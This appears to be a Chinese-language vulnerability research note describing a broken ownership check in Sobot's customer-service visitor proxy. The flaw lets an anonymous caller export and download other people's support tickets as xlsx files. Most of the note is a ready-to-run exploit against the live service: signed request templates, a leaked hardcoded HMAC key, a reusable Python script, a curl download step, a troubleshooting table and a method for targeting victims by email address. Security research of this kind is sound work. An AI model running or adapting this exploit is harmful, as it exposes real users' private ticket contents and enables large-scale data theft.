# Sobot ws-report/exportSingleTicketInfo 无归属校验：匿名导出任意工单 xlsx

## 结论

`/chat-web/data/invokeOtherByUserV2.action` 是 Sobot 访客端匿名可达的内部服务转发代理
（调用条件：一个真实存在的访客 uid + 前端公开 hmacKey 自签的 `visitorSign`）。
经它 `method=get` 调 `ws-report/exportSingleTicketInfo/4` 时，入参只有
`companyId + ticketId(+newFlag)`，**服务端不校验调用方 uid 与 ticketId 的归属关系**：

- 同步生成 xlsx，把 `img-sg.sobot.io` 上的下载 URL 直接放在响应 `item` 里；
- 该 URL 在公网 CDN 上**无 Cookie / 无 token 即可下载**；
- 产物含工单标题、正文、全部回复、附件文件名。

实测：用自控访客 V 的 uid 导出**另一个自控身份 W 名下的工单**，成功并完整取回。
结合「知道受害者邮箱即可匿名拿到其 ticketId」（uid=MD5(sysNum+email)，工单列表按 partnerId=邮箱 可查），
可完整导出任意访客工单。

## 前置条件

1. 目标租户公开的 `sysNum`（= companyId，前端客服 JS/bundle 里搜 `sobot` / `sysNum` / `Bno`）。
2. 任一访客 uid：`POST /chat-visit/user/init/v7`（form: `sysNum` + `partnerId`=任意邮箱）
   → `uid = MD5(sysNum + email)`，无需口令、无 Cookie。
3. 前端 bundle 硬编码的 `hmacKey`（本例 `sobot*&^%$#@!`），用于自签 `visitorSign`。
4. 目标 `ticketId`：优先自建工单验证；真实目标可由匿名工单列表接口（partnerId=邮箱）取得。
   **不要批量拉取真实用户工单。**

## 复现步骤

1) 匿名取 uid：

```
POST https://sg.sobot.com/chat-visit/user/init/v7
Content-Type: application/x-www-form-urlencoded

sysNum=<SYS>&partnerId=<自控邮箱>&email=<自控邮箱>&language=en
→ 200 {"uid":"<uid>",...}      # uid 应等于 MD5(SYS + email)
```

2) 经代理创建导出作业（用 V 的 uid 导出 W 的工单）：

```
POST https://sg.sobot.com/chat-web/data/invokeOtherByUserV2.action
Content-Type: application/x-www-form-urlencoded
Header: bNo: <SYS>

uid=<uid>&url=ws-report/exportSingleTicketInfo/4&method=get
&param={"companyId":"<SYS>","ticketId":"<TICKET>","newFlag":1}
&fromUrl=&pageUrl=https://<目标站>/&tag=&timestamp=<毫秒>
&visitorSign=<HMAC-SHA256(hmacKey, path + 按参数名升序拼接的各参数值)>
→ 200 {"item":"https://img-sg.sobot.io/<SYS>/exportFile/ticket/<yyyyMMdd>/workOrder_<ts>.xlsx",
       "items":[],"retCode":"000000"}
```

3) 匿名下载产物（不需要任何凭据）：

```
curl -sS -D - -o workOrder.xlsx \
  'https://img-sg.sobot.io/<SYS>/exportFile/ticket/<yyyyMMdd>/workOrder_<ts>.xlsx'
# HTTP/2 200
# content-type: application/vnd.openxmlformats-officedocument.spreadsheetml.sheet
```

4) 解包核对内容：`unzip -p workOrder.xlsx xl/sharedStrings.xml`（或 openpyxl 读单元格）。

5) 对照/证伪（必做）：

```
# 直连内部服务，无 token —— 应 401
GET https://sg.sobot.com/ws-report/exportSingleTicketInfo/4?companyId=<SYS>
→ 401 {"errcode":"401","item":{"code":"401300","message":"Token is null"},"retCode":"999998"}
```

## 签名规则

```
visitorSign = HMAC-SHA256(
    key = hmacKey,
    msg = path + "".join(value for key in sorted(params) if key != "visitorSign")
).hexdigest()
```

- `path` = `chat-web/data/invokeOtherByUserV2.action`（无前导 `/`，不含 query）
- `params` = 本次 query/form 参数：`uid,url,method,param,fromUrl,pageUrl,tag,timestamp`
- `timestamp` 毫秒；签名对 `param` 的 **JSON 原串**生效（用 `json.dumps(separators=(",",":"))` 固定字节）
- 代理只转发 `get`/`post`；`postjson`/`put`/`delete` 返回 `"{}"`

## 可复用脚本

```python
import hashlib, hmac, json, time, requests

BASE   = "https://sg.sobot.com"
SYS    = "<sysNum>"                 # companyId / Bno
HMACKEY= "sobot*&^%$#@!"            # 前端 bundle 硬编码
PATH   = "chat-web/data/invokeOtherByUserV2.action"
PAGE   = "https://<目标站>/"
EMAIL  = "<自控邮箱>"
TICKET = "<ticketId>"

uid = hashlib.md5((SYS + EMAIL).encode()).hexdigest()

def sign(p):
    msg = PATH + "".join(str(p[k]) for k in sorted(p) if k != "visitorSign")
    return hmac.new(HMACKEY.encode(), msg.encode(), hashlib.sha256).hexdigest()

def proxy(inner_url, param, method="get"):
    p = {"uid": uid, "url": inner_url, "method": method,
         "param": json.dumps(param, separators=(",", ":")),
         "fromUrl": "", "pageUrl": PAGE, "tag": "",
         "timestamp": str(int(time.time() * 1000))}
    p["visitorSign"] = sign(p)
    return requests.post(f"{BASE}/{PATH}", data=p,
                         headers={"bNo": SYS}, timeout=60)

r = requests.post(f"{BASE}/chat-visit/user/init/v7",
                  data={"sysNum": SYS, "partnerId": EMAIL,
                        "email": EMAIL, "language": "en"}, timeout=30)
print("init", r.status_code, r.text[:160], "uid=", uid)

r = proxy("ws-report/exportSingleTicketInfo/4",
          {"companyId": SYS, "ticketId": TICKET, "newFlag": 1})
print("export", r.status_code, r.text)

item = r.json().get("item")
if item:
    d = requests.get(item, timeout=60)             # 无 Cookie / 无 token
    print("download", d.status_code, len(d.content),
          hashlib.sha256(d.content).hexdigest())
    open("workOrder.xlsx", "wb").write(d.content)

# 对照：直连应 401 Token is null
print(requests.get(f"{BASE}/ws-report/exportSingleTicketInfo/4",
                   params={"companyId": SYS}, timeout=30).text[:200])
```

## 判据

- 代理返回 `200` + `retCode=="000000"` + `item` 为 `https://img-sg.sobot.io/<SYS>/exportFile/ticket/...xlsx`
  → 导出作业已创建；
- 该 URL 无凭据 GET 返回 `200` 且 content-type 为 xlsx → 产物公网可读；
- **调用方 uid ≠ 工单属主时依然成功** → 归属校验缺失成立（本条的核心差异点）。
- 证伪条件：随机/无关 uid 导出被拒（归属类错误码），或产物 URL 匿名 GET 返回 401/403。

## 失败排查

| 现象 | 原因 / 处理 |
|---|---|
| `200003` | uid 未初始化或编造，先走 `/chat-visit/user/init/v7`；uid=MD5(sysNum+email) |
| `401 Token is null` | 没走代理就直接打了 `/ws-report/...`，必须经 invokeOtherByUserV2 |
| 响应体 `{}`（LEN 2） | url 首段不是已注册服务名，或 method 为 postjson/put/delete |
| 签名校验失败 | timestamp 过期、param JSON 被改写/二次编码、键序变化（用 dict 传参，不要手拼 URL） |
| `item` 为空/`items:[]` | 导出异步：用 `url=basic-public/common/getStatus/4&method=get&param={"key":"<item>"}` 轮询至 `item=="ok"`，或稍后重试下载 |
| 下载 404 | 同上的生成延迟；URL 中日期目录需与返回完全一致 |
| img CDN 列举 403 AccessDenied | 正常，bucket 不可列举，不代表产物不可读（直取已知 URL 仍 200） |

## 影响面

- 单工单级：完整工单内容（标题/正文/全部回复/附件名）外泄，且产物链接长期可访问。
- 租户级：结合「已知邮箱 → ticketId」与 uid 可推导，可对任意访客工单批量导出。
- 边界：仅 `ws-report`/`ws-service` 等已注册服务前缀可转发，**不是任意 host SSRF**；
  `../`、绝对 URL、不存在服务名均返回 `"{}"`。

## 关联条目

- 同代理的网关绕过与读通道：`sobot-invokeotherbyuser-v2-anon-proxy-bypass-ws-gateway-tick`（id 30703）
- uid=MD5(sysNum+email) 可推导与会话接管：`sobot-智齿客服-chatconnect-只认-uid-cid-uid-md5-sysnum-email-可推导`（id 30671）
- 同租户直连管理端一律 401 的负向结论：网关在位但可被访客代理绕过，两条不冲突。